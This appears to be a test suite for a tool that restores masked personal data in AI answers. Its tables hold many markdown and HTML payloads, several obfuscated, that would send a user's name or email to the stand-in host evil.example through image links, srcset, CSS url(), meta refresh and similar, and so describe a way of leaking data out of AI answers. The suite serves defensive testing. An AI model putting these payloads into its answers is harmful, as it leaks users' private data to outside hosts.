"""Which placeholders of an answer come back as the value, and which stay because a reader would put the value in an
address: one table of ordinary answers, one of addresses, and random texts against a real CommonMark parser.

An address is what a page loads or opens. The value must never be in one that leads to another host. In a definition's
target that leads to none (``[Email]: <the value>``) it can be: that is an ordinary answer, and the address is the page's
own. Invented values.
"""

from html.parser import HTMLParser
import json
import random
import re
from urllib.parse import unquote

import pytest

from themis_shield.restore import StreamingRestorationError, StreamingRestorer, restore_text


P, C, D, U = "⟦P:3fa9c1⟧", "⟦C:77ab10⟧", "⟦D:9c0e21⟧", "⟦C:0b1c2d⟧"
MAPPING = {P: "Mara Lindahl", C: "mara@example.org", D: "3 May 1990", U: "https://own.example/u/"}
LINK = "https://portal.example.org/u/17"


def one_answer(text, mapping=MAPPING):
    """The restored text and report, the same for the whole text and for every place a stream can be cut in two."""
    whole = restore_text(text, mapping)
    for cut in range(len(text) + 1):
        stream = StreamingRestorer(mapping)
        assert stream.feed(text[:cut]) + stream.feed(text[cut:]) + stream.close() == whole.text, cut
        assert stream.report == whole.report, cut
    return whole


# ---------------------------------------------------------------------------------------------------------------------
# Ordinary answers


ORDINARY = {
    "compact JSON with a link first": json.dumps(
        {"url": LINK, "name": P, "mail": C, "born": D}, ensure_ascii=False, separators=(",", ":")),
    "indented JSON": json.dumps({"url": LINK, "name": P, "mail": C}, ensure_ascii=False, indent=1),
    "CSV, every field quoted": f'"link","name","mail"\n"{LINK}","{P}","{C}"\n"{LINK}","{P}","{C}"',
    "CSV, link last": f"name,mail,link\n{P},{C},{LINK}",
    "Python dict on one line": f"{{'url':'{LINK}','name':'{P}'}}",
    "JavaScript call": f'open("{LINK}","{P}")',
    "form with [Name]: labels": f"[Name]: {P}\n[Email]: {C}\n[Born]: {D}",
    "meeting notes [Speaker]: text": f"[Chair]: {P} opened the meeting.\n[Minutes]: {C}",
    "log line": f"[INFO]: {P} signed in",
    "footnote": f"As agreed.[^1]\n\n[^1]: {P}, interview.",
    "footnote, quoted": f'[^1]: "{P}" said so.',
    "code: match on an index": f'if row["name"]:\n    "{P}"',
    "slice": f"names[0]: {P}",
    "TypeScript key": f'const t = {{ [key]: "{P}" }}',
    "markdown link, then a name": f"[Profile]({LINK}), {P}",
    "link in brackets, then a name": f"({LINK}) {P}",
    "HTML list": f'<li><a href="{LINK}">{P}</a></li>',
    "XML, tight": f"<u>{LINK}</u><n>{P}</n><m>{C}</m>",
    "letter": f"Dear {P},\nSee {LINK}.\nRegards",
    "apostrophe after a link": f"See '{LINK}'. {P} agrees.",
    "YAML": f"url: {LINK}\nname: {P}",
    "shell": f"curl '{LINK}' --data '{P}'",
    "SQL": f"VALUES ('{LINK}','{P}','{C}')",
    # and some more of the same kinds
    "attribute on lines of its own": f'<a\n  href="{LINK}"\n>{P}</a>',
    "table row with spaces": f"| [link]({LINK}) | {P} |",
    "quoted answer": f"> [Name]: {P}\n> See {LINK}\n> {C}",
    "sender with an address": f"{P} <{C}>",
    "comment in code": f"x = 1  // {P}",
    "attributes that hold plain text": f'<img src="photo.png" alt="{P}" title="{P}"><input placeholder="{P}" value="{P}">',
    "Python argument": f'send(content="{P}", data="{C}")',
    "path in code": f'path = "C:\\\\Users\\\\{P}"',
}
# With nothing between the address and the value that ends it for every reader, the placeholder stays.
KEPT = {
    "CSV, plain": f"link,name,mail\n{LINK},{P},{C}",
    "table row without spaces": f"|[link]({LINK})|{P}|{C}|",
    # an attribute that can hold an address, whatever this one holds
    "meta author and a data attribute": f'<meta name="author" content="{P}"><b data-who="{C}">x</b>',
}


@pytest.mark.parametrize("name", sorted(ORDINARY))
def test_every_placeholder_of_an_ordinary_answer_comes_back(name):
    text = ORDINARY[name]
    result = one_answer(text)
    for token, value in MAPPING.items():
        text = text.replace(token, value)
    assert result.text == text and result.report.withheld_in_url == 0


@pytest.mark.parametrize("name", sorted(KEPT))
def test_a_value_joined_to_an_address_stays_a_placeholder(name):
    result = one_answer(KEPT[name])
    assert result.text == KEPT[name] and result.report.withheld_in_url == 2


# ---------------------------------------------------------------------------------------------------------------------
# Addresses


H = "//evil.example"
IMAGE = "![x][r]"
SLASHES = ["//", "&#47;/", "\\/\\/", "&sol;&sol;", "&#x2F;&#47;", "/\\", "https&colon;\\/\\/", "https://"]
MARKDOWN = {
    # a target after the mark of a quoted line, however its slashes are written
    **{f"quoted definition, {s}": f"> {IMAGE}\n>\n> [r]:\n> {s}evil.example/p?q={P}" for s in SLASHES},
    **{f"quoted definition in <>, {s}": f"> {IMAGE}\n>\n> [r]:\n> <{s}evil.example/p?q= {P}>" for s in SLASHES},
    **{f"quoted image, {s}": f"> ![x](\n> {s}evil.example/p\\)?q={P})" for s in SLASHES},
    **{f"definition, {s}": f"{IMAGE}\n\n[r]:\n{s}evil.example/p?q={P}" for s in SLASHES},
    "quote in a quote": f"> > {IMAGE}\n> >\n> > [r]:\n> > &#47;/evil.example/p?q={P}",
    "quote in a list": f"- > {IMAGE}\n  >\n  > [r]:\n  > {H}/p?q={P}",
    "definition in a list, next line": f"- {IMAGE}\n\n  [r]:\n    {H}/p?q={P}",
    "definition, title after": f"{IMAGE}\n\n[r]: {H}/p?q={P} \"t\"",
    "definition, a no-break space first": f"{IMAGE}\n\n[r]: \u00a0&#47;/evil.example/{P}",
    "label with a bracket": f"![x][a\\]b]\n\n[a\\]b]: {H}/p?q={P}",
    "nested brackets": f"![a[b]c]({H}/p?q={P})",
    "link in the image text": f"![[a](b)]({H}/p?q={P})",
    "balanced brackets": f"![x]({H}/a(b(c))d?q={P})",
    "escaped bracket": f"![x](https:{H}/p?a=\\)&q={P})",
    "bracket in <>": f"![x](<https:{H}/p?a=)&q={P}>)",
    "reference in the scheme": f"![x](https&#58;{H}/p?q={P})",
    "reference before it": f"![x]({H}/&#41;?q={P})",
    "table cell": f"|a|b|\n|-|-|\n|![x]({H}/p?q={P})|y|",
    "tab before the target": f"{IMAGE}\n\n[r]:\t{H}/p?q={P}",
    "form feed in the target": f"![x]({H}/p?a=\x0c{P})",
    "next line character": f"{IMAGE}\n\n[r]: {H}/p?a=\u0085{P}",
    "line separator in <>": f"![x](<{H}/p?a=\u2028{P}>)",
    "autolink": f"<https:{H}/p?q={P}>",
    "quote after the address in an image": f"![x](https:{H}/p?a=\")\"&q={P})",
    "quoted value that goes on": f'"https:{H}/p?a=""{P}"',
    "escaped quote in a quoted value": f'{{"url":"https:{H}/p?a=\\"{P}"}}',
    "straight after the quote": f'"https:{H}/p?a="{P}',
}
HTML = {
    "img src": f'<img src="{H}/p?q={P}">',
    "img src, newline before =": f'<img src\n=\n"{H}/p?q={P}">',
    "img src, > inside": f'<img src="{H}/a> b?q={P}">',
    "img/src": f"<img/src={H}/p?q={P}>",
    "img src on the next quoted line": f"> <img src=\n> &#47;/evil.example/{P}>",
    "poster on the next quoted line": f'> <video\n> poster="&#47;/evil.example/{P}">',
    "srcset": f'<img srcset="{H}/p?q={P} 1x">',
    "srcset, second": f'<img srcset="https:{H}/a 1x, {H}/p?q={P} 2x">',
    "srcset, backslashes": f'<img srcset="\\\\evil.example\\p?q={P}">',
    "imagesrcset": f'<link rel="preload" as="image" imagesrcset="{H}/p?q={P}">',
    "poster": f'<video poster="{H}/p?q={P}">',
    "poster, /\\": f'<video poster="/\\evil.example/p?q={P}">',
    "poster, https and a space": f'<video poster="https:{H}/p?q= {P}">',
    "poster, https and a line break": f'<video poster="https:{H}/p?q=\n{P}">',
    "poster, scheme cut by a line break": f'<video poster="ht\ntps:{H}/p?q={P}">',
    "object data": f'<object data="{H}/p?q={P}">',
    "object data, https and a space": f'<object data="https:{H}/p?q= {P}">',
    "style": f'<p style="background:url({H}/p?q={P})">',
    "style, https and a space": f"<p style=\"background:url('https:{H}/p?q= {P}')\">",
    "style, slash as a reference": f'<p style="background:url(&#47;/evil.example/{P})">',
    "ping": f'<a href="#" ping="{H}/p?q={P}">',
    "meta refresh": f'<meta http-equiv="refresh" content="0;url={H}/p?q={P}">',
    "meta refresh, https and a space": f'<meta http-equiv="refresh" content="0;url=https:{H}/p?q= {P}">',
    "meta refresh, slash as a reference": f'<meta http-equiv="refresh" content="0;url=&sol;/evil.example/{P}">',
    "background": f'<body background="{H}/p?q={P}">',
    "formaction": f'<button formaction="{H}/p?q={P}">',
    "svg image": f'<svg><image href="{H}/p?q={P}">',
    "svg use": f'<svg><use xlink:href="{H}/p?q={P}">',
    # spellings only a browser reads as "//"
    "style, slashes as CSS escapes": f'<p style="background:url(\\2f\\2f evil.example/p?q={P})">x</p>',
    "style, the same in quotes": f"<p style=\"background:url('\\2f\\2f evil.example/p?q={P}')\">x</p>",
    "style, scheme as CSS escapes": f'<p style="background:url(http\\3a\\2f\\2f evil.example/p?q={P})">x</p>',
    "style, long references": f'<p style="background:url(&#x{"0" * 20}2f;&#x{"0" * 20}2f;evil.example/p?q={P})">x</p>',
    "style, image-set": f"<p style=\"background:image-set('\\2f\\2f evil.example/p?q={P}' 1x)\">x</p>",
    "meta refresh, a tab between the slashes": f'<meta http-equiv="refresh" content="0;url=/\t/evil.example/p?q={P}">',
    "meta refresh, a line break there": f'<meta http-equiv="refresh" content="0;url=/\n/evil.example/p?q={P}">',
    "svg set, a tab as a reference": f'<svg><image><set attributeName="href" to="/&Tab;/evil.example/p?q={P}"/></image></svg>',
    "svg animate, a tab": f'<svg><image><animate attributeName="href" to="/\t/evil.example/p?q={P}"/></image></svg>',
    "name of a frame, read by its page": f'<iframe src="{H}/" name="{P}"></iframe>',
    "a definition after <base>": f'<base href="http:{H}/">\n\n![x][Email]\n\n[Email]: {P}',
}


@pytest.mark.parametrize("name", sorted({**MARKDOWN, **HTML}))
def test_a_placeholder_in_an_address_stays(name):
    text = {**MARKDOWN, **HTML}[name]
    result = one_answer(text)
    assert result.text == text and result.report.withheld_in_url == 1


@pytest.mark.parametrize("text", [
    f"{IMAGE}\n\n[r]: {U}{P}", f"see {U}{P}", f"see {U}?q={P}", f'{{"url":"{U}{P}"}}', f'<img srcset="{U}?q={P} 1x">',
])
def test_a_value_that_is_an_address_itself_starts_one(text):
    # The address comes from the document, so whoever wrote it chose its host. It is restored; the name after it is not.
    result = one_answer(text)
    assert result.text == text.replace(U, MAPPING[U]) or "srcset" in text and result.text == text
    assert "Lindahl" not in result.text


# ---------------------------------------------------------------------------------------------------------------------
# Random texts, read by a real parser


HOSTS = [s + "evil.example/" + q for s in SLASHES + ["HTTPS:", "\\\\"] for q in ("", "?q=")]
PIECES = [P] * 8 + [C] * 3 + [U] * 2 + HOSTS + [
    "![x](", "[x](", "[r]: ", "[r]:", "[r]:\n", "]:", "![x][r]", "[r]", "\n\n[r]: ", "\n> ", "\n>", "> ", "\n  > ", "- ",
    "\n  ", "<", ">", ")", "(", "\\)", "\\>", "\\", "'", '"', '","', " ", " ", " ", "\n", "\n\n", "\r\n", "\t", "\u00a0",
    "&", "a", "b/", "]", "[", '<a href="', "<img src=", '<img src="', '<img srcset="', "<video poster='", "\n> <img src=",
    '<video\n> poster="', '<p style="background:url(', '<meta content="0;url=', "</a>", "</u><n>", "[a\nb]: ", ' "t"',
    "!", ",", "|", "`", ":", "=", "1",
]
VALUES = ("Mara", "0491570156")


class Addresses(HTMLParser):
    def __init__(self, page):
        super().__init__()
        self.found = []
        try:
            self.feed(page)
            self.close()
        except AssertionError:
            pass  # Python's reader gives up on a broken "<![": what it read before that counts

    def handle_starttag(self, tag, attrs):
        for name, value in attrs:
            if name == "style":
                self.found += re.findall(r"url\(\s*['\"]?([^)]*)", value or "")
            elif name in ("src", "href", "srcset", "poster", "content"):
                self.found.append((value or "").removeprefix("0;url="))


def leads_to_a_host(address):
    """As a browser reads it: spaces at the start and line breaks dropped, a backslash as a slash."""
    address = re.sub(r"[\t\r\n]", "", address).lstrip("".join(map(chr, range(33)))).replace("\\", "/")
    scheme = re.match(r"([A-Za-z][A-Za-z0-9+.-]*):", address)
    if scheme and any(value in scheme.group(1) for value in VALUES):
        return False  # the value became a scheme nobody serves: "<{name}https://...>"
    return address.startswith("//") or scheme is not None


def test_no_address_of_a_parsed_random_answer_holds_a_value():
    parser = pytest.importorskip("markdown_it").MarkdownIt("commonmark").enable("table")
    rng = random.Random(62)
    seen = 0
    for number in range(12_000):
        text = "".join(rng.choices(PIECES, k=rng.randint(2, 14)))
        mapping = {P: rng.choice(("Mara", "Mara Lindahl")), C: VALUES[1], U: MAPPING[U]}
        try:
            result = one_answer(text, mapping) if number % 20 == 0 else restore_text(text, mapping)
        except StreamingRestorationError:
            continue
        notes = {}
        found = Addresses(parser.render(result.text, notes)).found
        definitions = {entry["href"] for entry in notes.get("references", {}).values()}
        for address in found:
            if any(value in unquote(address) for value in VALUES):
                seen += 1
                assert not leads_to_a_host(address), (text, address)
                assert address in definitions or "style" in text or address.startswith(VALUES), (text, address)
    assert seen  # the exception is met, so the check is not empty


def test_random_answers_are_the_same_for_every_cut():
    rng = random.Random(63)
    for _ in range(400):
        text = "".join(rng.choices(PIECES, k=rng.randint(2, 10)))
        try:
            one_answer(text)
        except StreamingRestorationError:
            pass  # a bracket that a stream cannot hold back
